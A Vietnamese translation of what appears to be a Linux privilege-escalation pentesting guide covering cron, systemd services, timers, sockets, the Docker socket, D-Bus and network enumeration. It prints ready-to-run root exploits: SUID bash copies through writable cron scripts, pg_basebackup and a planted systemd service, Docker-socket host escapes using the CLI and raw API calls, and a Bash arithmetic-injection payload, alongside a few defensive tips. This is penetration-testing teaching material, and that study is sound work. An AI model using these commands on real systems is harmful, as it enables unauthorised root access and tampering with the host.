Dữ liệu đầu vào cũng có thể đến từ siêu dữ liệu tệp hoặc một trường khác được đọc từ vị trí người dùng có thể ghi. Ví dụ, một tập lệnh dọn dẹp chạy với đặc quyền đọc thẻ `Producer` của ảnh rồi so sánh với `[[ "$producer" -eq "expected" ]]` sẽ thực hiện phép so sánh số học, dù biến đã được đặt trong dấu ngoặc kép. Hãy truy vết danh tính chạy tác vụ đã lên lịch, những tệp nào có thể cung cấp thẻ này, mọi bước biến đổi trước khi so sánh và hành vi chính xác của Bash. Với nhãn văn bản, hãy dùng phép so sánh chuỗi; với số, hãy xác thực đầu vào chỉ gồm chữ số thập phân trước khi thực hiện phép toán số học. Xem [quy tắc số học của Bash](https://www.gnu.org/software/bash/manual/html_node/Shell-Arithmetic.html).

- Mẫu dễ bị khai thác thường gặp:
  ```bash
  #!/bin/bash
  # Example: parse a log and "sum" a count field coming from the log
  while IFS=',' read -r ts user count rest; do
      # count is untrusted if the log is attacker-controlled
      (( total += count ))     # or: let "n=$count"
  done < /var/www/app/log/application.log
  ```

- Phép thử hành vi an toàn trong môi trường cục bộ cho cơ chế chỉ số mảng (không có tiến trình chạy với đặc quyền hoặc thay đổi tệp):
  ```bash
  code='x[$(printf marker >&2)]'
  [[ 200 -eq "$code" ]]
  # Bash may print "marker" while evaluating the arithmetic operand.
  ```

Hãy truy vết tập lệnh thực tế được lên lịch và đường dẫn đầu vào nguyên văn mà tập lệnh mở. Ngay cả khi bản thân tệp nhật ký không thể ghi được, người dùng có thể ghi và truy cập thư mục cha không có sticky bit vẫn có thể thay thế mục thư mục của tệp; `namei -l` giúp phân biệt các quyền đó. Một đường dẫn nhật ký có thể ghi khác, bộ lập lịch không thể đọc được hoặc trình phân tích không bao giờ đánh giá trường đó dưới dạng phép toán số học Bash đều không chứng minh được khả năng khai thác theo hướng này.

### <span class="translation-source-anchor" id="cron-script-overwriting-and-symlink"></span>Ghi đè tập lệnh cron và liên kết tượng trưng

Nếu bạn **có thể chỉnh sửa tập lệnh cron** do root thực thi, bạn có thể dễ dàng mở được shell:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > </PATH/CRON/SCRIPT>
#Wait until it is executed
/tmp/bash -p
```

Nếu tập lệnh do root thực thi sử dụng một **thư mục mà bạn có toàn quyền truy cập**, có thể bạn nên xóa thư mục đó rồi **tạo một thư mục liên kết tượng trưng đến thư mục khác** chứa tập lệnh do bạn kiểm soát

```bash
ln -d -s </PATH/TO/POINT> </PATH/CREATE/FOLDER>
```

### <span class="translation-source-anchor" id="symlink-validation-and-safer-file-handling"></span>Xác thực liên kết tượng trưng và xử lý tệp an toàn hơn

Khi rà soát các tập lệnh/tệp nhị phân có đặc quyền đọc hoặc ghi tệp theo đường dẫn, hãy kiểm tra cách chúng xử lý liên kết:

- `stat()` đi theo liên kết tượng trưng và trả về siêu dữ liệu của đích.
- `lstat()` trả về siêu dữ liệu của chính liên kết.
- `readlink -f` và `namei -l` giúp phân giải đích cuối cùng và hiển thị quyền của từng thành phần đường dẫn.

```bash
readlink -f /path/to/link
namei -l /path/to/link
```

Đối với người bảo vệ hệ thống/nhà phát triển, các biện pháp an toàn hơn để chống thủ thuật liên kết tượng trưng bao gồm:

- `O_EXCL` cùng với `O_CREAT`: không tạo nếu đường dẫn đã tồn tại (ngăn chặn các liên kết/tệp do kẻ tấn công tạo sẵn).
- `openat()`: thao tác tương đối với bộ mô tả tệp của một thư mục đáng tin cậy.
- `mkstemp()`: tạo tệp tạm thời một cách nguyên tử với quyền an toàn.

### <span class="translation-source-anchor" id="custom-signed-cron-binaries-with-writable-payloads"></span>Tệp nhị phân cron có chữ ký tùy chỉnh và tải trọng có thể ghi
Một người dùng thông thường có thể ghi vào đúng tệp nhị phân mà tác vụ cron chạy dưới quyền root sử dụng thì có thể vượt qua ranh giới đặc quyền, nhưng cơ chế kiểm tra chữ ký tùy chỉnh có thể từ chối tệp thay thế chưa ký. Trong trường hợp được ghi nhận, tệp ELF thuộc sở hữu của root có chế độ quyền `0760`, cho phép thành viên trong nhóm ghi vào tệp, trong khi chủ sở hữu root có thể thực thi tệp. Dấu vết tiến trình hiển thị cho thấy `objcopy` trích xuất `.text_sig` trước khi tác vụ chạy tệp nhị phân; không thể đọc toàn bộ tập lệnh xác minh.<sup>[[2]](#references)</sup>

Tệp thay thế đã chạy thành công được ký bằng công cụ ký ELF, sử dụng vật liệu ký riêng tư bị rò rỉ. [Tài liệu định dạng](https://github.com/NUAA-WatchDog/linux-elf-binary-signer) mô tả một phần chữ ký được tạo từ `.text` của tệp thực thi. Chỉ thêm chứng chỉ hoặc một chuỗi khớp vào `.text_sig` không cho thấy rằng việc đó đáp ứng được cơ chế xác minh chưa được biết đến. Hãy kiểm tra đường dẫn được lên lịch thực thi thực tế, quyền ghi hiệu lực, cách gọi dưới quyền root và chính sách xác minh trước khi kết luận rằng tệp nhị phân có chữ ký nhưng ghi được là có thể bị khai thác. Chỉ riêng phần `.text_sig` là một manh mối cần rà soát.

### <span class="translation-source-anchor" id="frequent-cron-jobs"></span>Tác vụ cron chạy thường xuyên

Bạn có thể giám sát các tiến trình để tìm những tiến trình được thực thi mỗi 1, 2 hoặc 5 phút. Có thể bạn tận dụng được điều này để leo thang đặc quyền.

Ví dụ, để **giám sát mỗi 0,1 giây trong 1 phút**, **sắp xếp theo lệnh được thực thi ít nhất** rồi xóa các lệnh đã được thực thi nhiều nhất, bạn có thể làm như sau:

```bash
for i in $(seq 1 610); do ps -e --format cmd >> /tmp/monprocs.tmp; sleep 0.1; done; sort /tmp/monprocs.tmp | uniq -c | grep -v "\[" | sed '/^.\{200\}./d' | sort | grep -E -v "\s*[6-9][0-9][0-9]|\s*[0-9][0-9][0-9][0-9]"; rm /tmp/monprocs.tmp;
```

**Bạn cũng có thể dùng** [**pspy**](https://github.com/DominicBreuker/pspy/releases) (công cụ này sẽ giám sát và liệt kê mọi tiến trình được khởi chạy).

### <span class="translation-source-anchor" id="root-backups-that-preserve-attacker-set-mode-bits-pg_basebackup"></span>Sao lưu bằng quyền root giữ nguyên các bit chế độ do kẻ tấn công đặt (pg_basebackup)

Nếu một cron chạy dưới quyền sở hữu của root gọi `pg_basebackup` (hoặc bất kỳ lệnh sao chép đệ quy nào) trên thư mục cơ sở dữ liệu mà bạn có thể ghi, bạn có thể cài một **tệp nhị phân SUID/SGID** để nó được sao chép lại dưới dạng **root:root** với các bit chế độ tương tự vào đầu ra sao lưu.<sup>[[26]](#references)</sup>

Quy trình phát hiện thường gặp (với tư cách người dùng DB có ít quyền):
- Dùng `pspy` để phát hiện một cron của root gọi lệnh nào đó như `/usr/lib/postgresql/14/bin/pg_basebackup -h /var/run/postgresql -U postgres -D /opt/backups/current/` mỗi phút.
- Xác nhận cụm nguồn (ví dụ: `/var/lib/postgresql/14/main`) cho phép bạn ghi và đích (`/opt/backups/current`) thuộc sở hữu của root sau khi tác vụ chạy.

Exploit:

```bash
# As the DB service user owning the cluster directory
cd /var/lib/postgresql/14/main
cp /bin/bash .
chmod 6777 bash

# Wait for the next root backup run (pg_basebackup preserves permissions)
ls -l /opt/backups/current/bash  # expect -rwsrwsrwx 1 root root ... bash
/opt/backups/current/bash -p    # root shell without dropping privileges
```

Cách này hiệu quả vì `pg_basebackup` giữ nguyên các bit chế độ của tệp khi sao chép cụm; khi được root gọi, các tệp đích kế thừa **quyền sở hữu của root + SUID/SGID do kẻ tấn công chọn**. Bất kỳ quy trình sao lưu/sao chép đặc quyền tương tự nào giữ nguyên quyền và ghi vào vị trí có thể thực thi đều dễ bị tấn công.

### <span class="translation-source-anchor" id="invisible-cron-jobs"></span>Các tác vụ cron ẩn

Có thể tạo một tác vụ cron **đặt ký tự xuống dòng về đầu dòng sau dấu chú thích** (không có ký tự dòng mới), và tác vụ cron vẫn hoạt động. Ví dụ (hãy chú ý ký tự xuống dòng về đầu dòng):

```bash
#This is a comment inside a cron config file\r* * * * * echo "Surprise!"
```

Để phát hiện loại mục ẩn này, hãy kiểm tra các tệp cron bằng công cụ hiển thị ký tự điều khiển:

```bash
cat -A /etc/crontab
cat -A /etc/cron.d/*
sed -n 'l' /etc/crontab /etc/cron.d/* 2>/dev/null
xxd /etc/crontab | head
```

## <span class="translation-source-anchor" id="services"></span>Dịch vụ

### <span class="translation-source-anchor" id="writable-service-files"></span>Các tệp _.service_ có thể ghi

Kiểm tra xem bạn có thể ghi vào bất kỳ tệp `.service` nào không; nếu có, bạn **có thể sửa đổi tệp** để tệp **thực thi** **cửa hậu của bạn khi** dịch vụ được **khởi động**, **khởi động lại** hoặc **dừng** (có thể bạn cần chờ đến khi máy được khởi động lại).\
Ví dụ, tạo cửa hậu trong tệp .service bằng **`ExecStart=/tmp/script.sh`**

### <span class="translation-source-anchor" id="writable-service-binaries"></span>Các tệp nhị phân dịch vụ có thể ghi

Hãy nhớ rằng nếu bạn **có quyền ghi vào các tệp nhị phân được dịch vụ thực thi**, bạn có thể thay chúng bằng cửa hậu để khi dịch vụ được chạy lại, các cửa hậu sẽ được thực thi.

### <span class="translation-source-anchor" id="systemd-path---relative-paths"></span>PATH của systemd - Đường dẫn tương đối

Bạn có thể xem PATH mà **systemd** sử dụng bằng lệnh:

```bash
systemctl show-environment
```

Nếu phát hiện mình có thể **ghi** vào bất kỳ thư mục nào trong đường dẫn, bạn có thể **leo thang đặc quyền**. Bạn cần tìm các **đường dẫn tương đối được sử dụng trong tệp cấu hình dịch vụ** , chẳng hạn như:

```bash
ExecStart=faraday-server
ExecStart=/bin/sh -ec 'ifup --allow=hotplug %I; ifquery --state %I'
ExecStop=/bin/sh "uptux-vuln-bin3 -stuff -hello"
```

Sau đó, tạo một **tệp thực thi** có **cùng tên với tệp nhị phân trong đường dẫn tương đối** bên trong thư mục PATH của systemd mà bạn có thể ghi vào; khi dịch vụ được yêu cầu thực hiện hành động dễ bị tấn công (**Khởi động**, **Dừng**, **Tải lại**), **cửa hậu của bạn sẽ được thực thi** (người dùng không có đặc quyền thường không thể khởi động/dừng dịch vụ, nhưng hãy kiểm tra xem bạn có thể dùng `sudo -l` không).

**Tìm hiểu thêm về dịch vụ qua `man systemd.service`.**

## <span class="translation-source-anchor" id="timers"></span>**Bộ định thời**

**Bộ định thời** là các tệp đơn vị systemd có tên kết thúc bằng `**.timer**`, dùng để điều khiển các tệp `**.service**` hoặc sự kiện. **Bộ định thời** có thể được dùng thay cho cron vì chúng hỗ trợ sẵn các sự kiện theo thời gian lịch và sự kiện theo thời gian đơn điệu, đồng thời có thể chạy bất đồng bộ.

Bạn có thể liệt kê tất cả bộ hẹn giờ bằng lệnh:

```bash
systemctl list-timers --all
```

### <span class="translation-source-anchor" id="writable-timers"></span>Bộ hẹn giờ có thể ghi

Nếu bạn có thể sửa đổi một bộ hẹn giờ, bạn có thể khiến nó thực thi một số đơn vị systemd.unit (như `.service` hoặc `.target`)

```bash
Unit=backdoor.service
```

Trong tài liệu, bạn có thể đọc về Unit:

> Đơn vị cần kích hoạt khi bộ hẹn giờ này hết hạn. Đối số là tên đơn vị có hậu tố không phải là ".timer". Nếu không được chỉ định, giá trị này mặc định là một dịch vụ có cùng tên với đơn vị bộ hẹn giờ, ngoại trừ phần hậu tố. (Xem ở trên.) Bạn nên đặt tên giống hệt nhau cho đơn vị được kích hoạt và đơn vị bộ hẹn giờ, ngoại trừ phần hậu tố.

Do đó, để lạm dụng quyền này, bạn cần:

- Tìm một đơn vị systemd nào đó (như `.service`) đang **thực thi tệp nhị phân có thể ghi**
- Tìm một đơn vị systemd đang **thực thi đường dẫn tương đối** và bạn có **quyền ghi** đối với **PATH của systemd** (để mạo danh tệp thực thi đó)

**Tìm hiểu thêm về bộ hẹn giờ bằng `man systemd.timer`.**

### <span class="translation-source-anchor" id="enabling-timer"></span>**Bật bộ hẹn giờ**

Để bật bộ hẹn giờ, bạn cần có quyền root và thực thi:

```bash
sudo systemctl enable backu2.timer
Created symlink /etc/systemd/system/multi-user.target.wants/backu2.timer → /lib/systemd/system/backu2.timer.
```

Lưu ý, **bộ hẹn giờ** được **kích hoạt** bằng cách tạo một liên kết tượng trưng đến nó tại `/etc/systemd/system/<WantedBy_section>.wants/<name>.timer`

## <span class="translation-source-anchor" id="sockets"></span>Socket

Socket miền Unix (UDS) cho phép **các tiến trình giao tiếp** trên cùng hoặc khác máy trong mô hình máy khách-máy chủ. Chúng sử dụng các tệp bộ mô tả Unix tiêu chuẩn để giao tiếp giữa các máy tính và được thiết lập thông qua các tệp `.socket`.<sup>[[14]](#references)</sup>

Có thể cấu hình socket bằng các tệp `.socket`.

**Tìm hiểu thêm về socket bằng `man systemd.socket`.** Trong tệp này, có thể cấu hình một số tham số đáng chú ý:

- `ListenStream`, `ListenDatagram`, `ListenSequentialPacket`, `ListenFIFO`, `ListenSpecial`, `ListenNetlink`, `ListenMessageQueue`, `ListenUSBFunction`: Các tùy chọn này khác nhau, nhưng có thể dùng bản tóm tắt để **chỉ ra socket sẽ lắng nghe ở đâu** (đường dẫn của tệp socket AF_UNIX, địa chỉ IPv4/6 và/hoặc số cổng cần lắng nghe, v.v.)
- `Accept`: Nhận một đối số kiểu boolean. Nếu **true**, một **phiên bản dịch vụ sẽ được khởi chạy cho mỗi kết nối đến** và chỉ socket kết nối được chuyển cho phiên bản đó. Nếu **false**, tất cả socket đang lắng nghe sẽ được **chuyển cho đơn vị dịch vụ được khởi chạy**, và chỉ một đơn vị dịch vụ được khởi chạy để xử lý tất cả kết nối. Giá trị này bị bỏ qua đối với socket datagram và FIFO, nơi một đơn vị dịch vụ duy nhất luôn xử lý tất cả lưu lượng đến. **Mặc định là false**. Vì lý do hiệu năng, bạn nên chỉ viết daemon mới theo cách phù hợp với `Accept=no`.
- `ExecStartPre`, `ExecStartPost`: Nhận một hoặc nhiều dòng lệnh, lần lượt được **thực thi trước** hoặc **sau khi** các **socket**/FIFO lắng nghe được **tạo** và gắn kết. Token đầu tiên của dòng lệnh phải là tên tệp tuyệt đối, theo sau là các đối số dành cho tiến trình.
- `ExecStopPre`, `ExecStopPost`: Các **lệnh** bổ sung được **thực thi trước** hoặc **sau** khi các **socket**/FIFO lắng nghe được **đóng** và gỡ bỏ tương ứng.
- `Service`: Chỉ định tên đơn vị **dịch vụ** cần **kích hoạt** khi có **lưu lượng truy cập đến**. Cài đặt này chỉ được phép với các socket có Accept=no. Mặc định, đây là dịch vụ có cùng tên với socket (thay phần hậu tố). Trong hầu hết trường hợp, bạn không cần dùng tùy chọn này.

### <span class="translation-source-anchor" id="writable-socket-files"></span>Các tệp .socket có quyền ghi

Nếu tìm thấy một tệp `.socket` có thể **ghi** , bạn có thể **thêm** nội dung như sau vào đầu phần `[Socket]`: `ExecStartPre=/home/kali/sys/backdoor`; khi đó backdoor sẽ được thực thi trước khi socket được tạo. Do đó, có lẽ bạn sẽ **phải đợi đến khi máy được khởi động lại.**\
_Lưu ý rằng hệ thống phải đang sử dụng cấu hình tệp socket đó; nếu không, backdoor sẽ không được thực thi_

### <span class="translation-source-anchor" id="socket-activation--writable-unit-path-create-missing-service"></span>Kích hoạt socket + đường dẫn đơn vị có quyền ghi (tạo dịch vụ còn thiếu)

Một cấu hình sai khác có tác động lớn là:

- một đơn vị socket có `Accept=no` và `Service=<name>.service`
- thiếu đơn vị dịch vụ được tham chiếu
- kẻ tấn công có thể ghi vào `/etc/systemd/system` (hoặc một đường dẫn tìm kiếm đơn vị khác)

Trong trường hợp đó, kẻ tấn công có thể tạo `<name>.service`, sau đó gửi lưu lượng đến socket để systemd tải và thực thi dịch vụ mới với quyền root.

Quy trình nhanh:

```bash
systemctl cat vuln.socket
# [Socket]
# Accept=no
# Service=vuln.service
```

```bash
cat >/etc/systemd/system/vuln.service <<'EOF'
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /var/tmp/rootbash && chmod 4755 /var/tmp/rootbash'
EOF
nc -q0 127.0.0.1 9999
/var/tmp/rootbash -p
```

### <span class="translation-source-anchor" id="writable-sockets"></span>Socket có quyền ghi

Nếu bạn **xác định được socket nào có quyền ghi** (_ở đây chúng ta đang nói về Unix Socket, không phải các tệp cấu hình `.socket`_), thì **bạn có thể giao tiếp** với socket đó và có thể khai thác lỗ hổng.

### <span class="translation-source-anchor" id="enumerate-unix-sockets"></span>Liệt kê Unix Socket

```bash
netstat -a -p --unix
```

### <span class="translation-source-anchor" id="raw-connection"></span>Kết nối thô

```bash
#apt-get install netcat-openbsd
nc -U /tmp/socket  #Connect to UNIX-domain stream socket
nc -uU /tmp/socket #Connect to UNIX-domain datagram socket

#apt-get install socat
socat - UNIX-CLIENT:/dev/socket #connect to UNIX-domain socket, irrespective of its type
```

**Ví dụ khai thác:**


{{#ref}}
../../network-information/socket-command-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="http-sockets"></span>Socket HTTP

Lưu ý rằng có thể có một số **socket đang lắng nghe yêu cầu HTTP** (_ý tôi không phải là các tệp .socket mà là các tệp đóng vai trò như Unix Socket_). Bạn có thể kiểm tra bằng cách:

```bash
curl --max-time 2 --unix-socket /path/to/socket/file http://localhost/
```

Nếu socket **phản hồi một yêu cầu HTTP** , bạn có thể **giao tiếp** với nó và có thể **khai thác một lỗ hổng nào đó**.

### <span class="translation-source-anchor" id="writable-docker-socket"></span>Socket Docker có quyền ghi

Socket Docker, thường nằm tại `/var/run/docker.sock`, là một tệp quan trọng cần được bảo vệ. Theo mặc định, người dùng `root` và các thành viên của nhóm `docker` có quyền ghi. Quyền ghi vào socket này có thể dẫn đến việc leo thang đặc quyền. Dưới đây là giải thích cách thực hiện và các phương pháp thay thế nếu không có Docker CLI.

#### <span class="translation-source-anchor" id="privilege-escalation-with-docker-cli"></span>**Leo thang đặc quyền bằng Docker CLI**

Nếu có quyền ghi vào Docker socket, bạn có thể leo thang đặc quyền bằng các lệnh sau:<sup>[[15]](#references)</sup>

```bash
docker -H unix:///var/run/docker.sock run -v /:/host -it ubuntu chroot /host /bin/bash
docker -H unix:///var/run/docker.sock run -it --privileged --pid=host debian nsenter -t 1 -m -u -n -i sh
```

Các lệnh này cho phép bạn chạy một container có quyền truy cập cấp root vào hệ thống tệp của máy chủ.

#### <span class="translation-source-anchor" id="using-docker-api-directly"></span>**Sử dụng trực tiếp Docker API**

Trong trường hợp không có Docker CLI, vẫn có thể khai thác Docker socket bằng HTTP thô qua Unix socket. Quy trình đáng tin cậy nhất là:

- tạo một container trợ giúp chạy lâu dài, gắn kết thư mục gốc của máy chủ
- khởi động container đó
- tạo một phiên bản `exec` bên trong container trợ giúp đó
- khởi động phiên bản `exec` và đọc kết quả trả về qua API

**Liệt kê các image Docker**

```bash
curl --unix-socket /var/run/docker.sock http://localhost/images/json
```

**Tạo và khởi động container trợ giúp**

```bash
HELPER=helper

curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine:3.20","Cmd":["sleep","99999"],"HostConfig":{"Binds":["/:/host"]}}' \
  "http://localhost/v1.47/containers/create?name=${HELPER}"

curl --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/v1.47/containers/${HELPER}/start"
```

**Tạo một phiên bản exec**

```bash
EXEC_ID=$(
  curl -s --unix-socket /var/run/docker.sock \
    -H "Content-Type: application/json" \
    -d '{"AttachStdout":true,"AttachStderr":true,"Tty":true,"Cmd":["sh","-lc","find /host/root -maxdepth 1 -type f"]}' \
    "http://localhost/v1.47/containers/${HELPER}/exec" \
  | tr -d '\n' \
  | sed -n 's/.*"Id":"\([^"]*\)".*/\1/p'
)
```

**Khởi động phiên bản exec và đọc kết quả**

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Detach":false,"Tty":true}' \
  "http://localhost/v1.47/exec/${EXEC_ID}/start"
```

Mẫu này thường đáng tin cậy hơn việc cố điều khiển `attach` thủ công bằng `socat` hoặc `nc -U`. Khi có thể tạo container trợ giúp với `/:/host`, bạn có thể dùng các phiên bản `exec` bổ sung để đọc những tệp như `/host/root/...`, thêm khóa SSH vào `/host/root/.ssh` hoặc chỉnh sửa các tệp khởi động của máy chủ.

### <span class="translation-source-anchor" id="others"></span>Khác

Lưu ý rằng nếu bạn có quyền ghi vào Docker socket vì đang **ở trong nhóm `docker`** , thì bạn có [**nhiều cách hơn để leo thang đặc quyền**](../../user-information/interesting-groups-linux-pe/index.html#docker-group). Nếu [**Docker API đang lắng nghe trên một cổng** , bạn cũng có thể xâm nhập API này](../../../network-services-pentesting/2375-pentesting-docker.md#compromising).

Xem **thêm các cách thoát khỏi container hoặc khai thác môi trường chạy container để leo thang đặc quyền** tại:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Leo thang đặc quyền với Containerd (ctr)

Nếu phát hiện mình có thể dùng lệnh **`ctr`** , hãy đọc trang sau vì **bạn có thể khai thác lệnh này để leo thang đặc quyền**:


{{#ref}}
../../containers-namespaces/containerd-ctr-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="runc-privilege-escalation"></span>Leo thang đặc quyền với **RunC**

Nếu bạn thấy mình có thể sử dụng lệnh **`runc`** , hãy đọc trang sau vì **bạn có thể lợi dụng nó để leo thang đặc quyền**:


{{#ref}}
../../containers-namespaces/runc-privilege-escalation.md
{{#endref}}

## **D-Bus**

D-Bus là một **hệ thống giao tiếp liên tiến trình (IPC)** tinh vi, cho phép các ứng dụng tương tác và chia sẻ dữ liệu hiệu quả. Được thiết kế cho các hệ thống Linux hiện đại, D-Bus cung cấp một khuôn khổ mạnh mẽ cho nhiều hình thức giao tiếp giữa các ứng dụng.<sup>[[16]](#references)</sup>

Hệ thống này rất linh hoạt, hỗ trợ IPC cơ bản giúp tăng cường trao đổi dữ liệu giữa các tiến trình, tương tự như **socket miền UNIX được cải tiến**. Ngoài ra, hệ thống còn hỗ trợ phát quảng bá sự kiện hoặc tín hiệu, giúp các thành phần hệ thống tích hợp liền mạch. Ví dụ: tín hiệu từ một daemon Bluetooth thông báo có cuộc gọi đến có thể khiến trình phát nhạc tắt tiếng, từ đó nâng cao trải nghiệm người dùng. Ngoài ra, D-Bus hỗ trợ hệ thống đối tượng từ xa, giúp đơn giản hóa các yêu cầu dịch vụ và lời gọi phương thức giữa các ứng dụng, tinh giản những quy trình vốn phức tạp.

D-Bus hoạt động theo **mô hình cho phép/từ chối**, quản lý quyền đối với thông điệp (lời gọi phương thức, phát tín hiệu, v.v.) dựa trên tác động tổng hợp của các quy tắc chính sách phù hợp. Các chính sách này quy định những tương tác với bus, và có thể cho phép leo thang đặc quyền thông qua việc khai thác các quyền đó.

Ví dụ về chính sách như vậy trong `/etc/dbus-1/system.d/wpa_supplicant.conf` được trình bày bên dưới, nêu rõ quyền của người dùng root trong việc sở hữu, gửi và nhận thông điệp từ `fi.w1.wpa_supplicant1`.

Các chính sách không chỉ định người dùng hoặc nhóm sẽ được áp dụng cho tất cả, còn các chính sách trong ngữ cảnh "default" áp dụng cho mọi trường hợp không thuộc phạm vi của chính sách cụ thể khác.

```xml
<policy user="root">
    <allow own="fi.w1.wpa_supplicant1"/>
    <allow send_destination="fi.w1.wpa_supplicant1"/>
    <allow send_interface="fi.w1.wpa_supplicant1"/>
    <allow receive_sender="fi.w1.wpa_supplicant1" receive_type="signal"/>
</policy>
```

**Tìm hiểu cách liệt kê và khai thác giao tiếp D-Bus tại đây:**


{{#ref}}
../../processes-crontab-systemd-dbus/d-bus-enumeration-and-command-injection-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="network"></span>**Mạng**

Việc liệt kê mạng và xác định vị trí của máy luôn rất thú vị.

### <span class="translation-source-anchor" id="generic-enumeration"></span>Liệt kê thông tin chung

```bash
#Hostname, hosts and DNS
cat /etc/hostname /etc/hosts /etc/resolv.conf
dnsdomainname

#NSS resolution order (hosts file vs DNS)
grep -E '^(hosts|networks):' /etc/nsswitch.conf
getent hosts localhost

#Content of /etc/inetd.conf & /etc/xinetd.conf
cat /etc/inetd.conf /etc/xinetd.conf

#Interfaces
cat /etc/networks
(ifconfig || ip a)
(ip -br addr || ip addr show)

#Routes and policy routing (pivot paths)
ip route
ip -6 route
ip rule
ip route get 1.1.1.1

#L2 neighbours
(arp -e || arp -a || ip neigh)

#Neighbours
(arp -e || arp -a)
(route || ip n)

#L2 topology (VLANs/bridges/bonds)
ip -d link
bridge link 2>/dev/null

#Network namespaces (hidden interfaces/routes in containers)
ip netns list 2>/dev/null
ls /var/run/netns/ 2>/dev/null
nsenter --net=/proc/1/ns/net ip a 2>/dev/null

#Iptables rules
(timeout 1 iptables -L 2>/dev/null; cat /etc/iptables/* | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null)

#nftables and firewall wrappers (modern hosts)
sudo nft list ruleset 2>/dev/null
sudo nft list ruleset -a 2>/dev/null
sudo ufw status verbose 2>/dev/null
sudo firewall-cmd --state 2>/dev/null
sudo firewall-cmd --list-all 2>/dev/null

#Forwarding / asymmetric routing / conntrack state
sysctl net.ipv4.ip_forward net.ipv6.conf.all.forwarding net.ipv4.conf.all.rp_filter 2>/dev/null
sudo conntrack -L 2>/dev/null | head -n 20

#Files used by network services
lsof -i
```

Nếu có mục `/etc/inetd.conf` đang hoạt động chạy GNU Inetutils `telnetd` với quyền root, hãy kiểm tra phiên bản nhị phân được cấu hình và tiến trình lắng nghe cục bộ, ngay cả khi cổng chỉ được liên kết với địa chỉ loopback. GNU Inetutils từ phiên bản 1.9.3 đến 2.7 có [lỗ hổng bỏ qua xác thực Telnet](https://seclists.org/oss-sec/2026/q1/89), trong đó giá trị `USER` do máy khách cung cấp được chuyển tới `login -f` (CVE-2026-24061). Thông tin về tiến trình hoặc chuỗi phiên bản chỉ là dấu hiệu; hãy xác nhận trạng thái bản vá của nhà cung cấp và daemon thực tế trước khi kết luận dịch vụ bị lộ. [Hướng dẫn về Telnet](../../../network-services-pentesting/pentesting-telnet.md) có thêm thông tin chi tiết.

### <span class="translation-source-anchor" id="outbound-filtering-quick-triage"></span>Phân loại nhanh việc lọc lưu lượng đi ra

Nếu máy chủ có thể chạy lệnh nhưng các kết nối gọi ngược không thành công, hãy nhanh chóng phân biệt việc lọc DNS, giao thức truyền tải, proxy và định tuyến:

```bash
# DNS over UDP and TCP (TCP fallback often survives UDP/53 filters)
dig +time=2 +tries=1 @1.1.1.1 google.com A
dig +tcp +time=2 +tries=1 @1.1.1.1 google.com A

# Common outbound ports
for p in 22 25 53 80 443 587 8080 8443; do nc -vz -w3 example.org "$p"; done

# Route/path clue for 443 filtering
sudo traceroute -T -p 443 example.org 2>/dev/null || true

# Proxy-enforced environments and remote-DNS SOCKS testing
env | grep -iE '^(http|https|ftp|all)_proxy|no_proxy'
curl --socks5-hostname <ip>:1080 https://ifconfig.me
```

### <span class="translation-source-anchor" id="open-ports"></span>Các cổng đang mở

Trước khi truy cập máy, hãy luôn kiểm tra các dịch vụ mạng đang chạy mà bạn chưa thể tương tác:

```bash
(netstat -punta || ss --ntpu)
(netstat -punta || ss --ntpu) | grep "127.0"
ss -tulpn
#Quick view of local bind addresses (great for hidden/isolated interfaces)
ss -tulpn | awk '{print $5}' | sort -u
```

Phân loại các tiến trình lắng nghe theo địa chỉ liên kết:

- `0.0.0.0` / `[::]`: mở trên tất cả các giao diện cục bộ.
- `127.0.0.1` / `::1`: chỉ dùng cục bộ (các ứng viên tốt để tạo đường hầm/chuyển tiếp).
- Các IP nội bộ cụ thể (ví dụ: `10.x`, `172.16/12`, `192.168.x`, `fe80::`): thường chỉ có thể truy cập từ các phân đoạn mạng nội bộ.

### <span class="translation-source-anchor" id="local-only-service-triage-workflow"></span>Quy trình phân loại dịch vụ chỉ dùng cục bộ

Khi chiếm được một máy chủ, các dịch vụ chỉ lắng nghe trên `127.0.0.1` thường lần đầu tiên có thể được truy cập từ shell của bạn. Quy trình nhanh tại máy cục bộ như sau:

```bash
# 1) Find local listeners
ss -tulnp

# 2) Discover open localhost TCP ports
nmap -Pn --open -p- 127.0.0.1

# 3) Fingerprint only discovered ports
nmap -Pn -sV -p <ports> 127.0.0.1

# 4) Manually interact / banner grab
nc 127.0.0.1 <port>
printf 'HELP\r\n' | nc 127.0.0.1 <port>
```

### <span class="translation-source-anchor" id="linpeas-as-a-network-scanner-network-only-mode"></span>Dùng LinPEAS làm trình quét mạng (chế độ chỉ quét mạng)

Ngoài các bước kiểm tra PE cục bộ, linPEAS có thể chạy như một trình quét mạng chuyên dụng. Công cụ này dùng các tệp nhị phân có sẵn trong `$PATH` (thường là `fping`, `ping`, `nc`, `ncat`) và không cài đặt công cụ nào.

```bash
# Auto-discover subnets + hosts + quick ports
./linpeas.sh -t

# Host discovery in CIDR
./linpeas.sh -d 10.10.10.0/24

# Host discovery + custom ports
./linpeas.sh -d 10.10.10.0/24 -p 22,80,443

# Scan one IP (default/common ports)
./linpeas.sh -i 10.10.10.20

# Scan one IP with selected ports
./linpeas.sh -i 10.10.10.20 -p 21,22,80,443
```

Nếu bạn truyền `-d`, `-p` hoặc `-i` mà không có `-t`, linPEAS sẽ hoạt động như một trình quét mạng thuần túy (bỏ qua các bước kiểm tra leo thang đặc quyền còn lại).

### <span class="translation-source-anchor" id="sniffing"></span>Nghe lén lưu lượng

Kiểm tra xem bạn có thể nghe lén lưu lượng hay không. Nếu có, bạn có thể lấy được một số thông tin xác thực.

```
timeout 1 tcpdump
```

Một số bước kiểm tra thực tế nhanh:

```bash
#Can I capture without full sudo?
which dumpcap && getcap "$(which dumpcap)"

#Find capture interfaces
tcpdump -D
ip -br addr
```

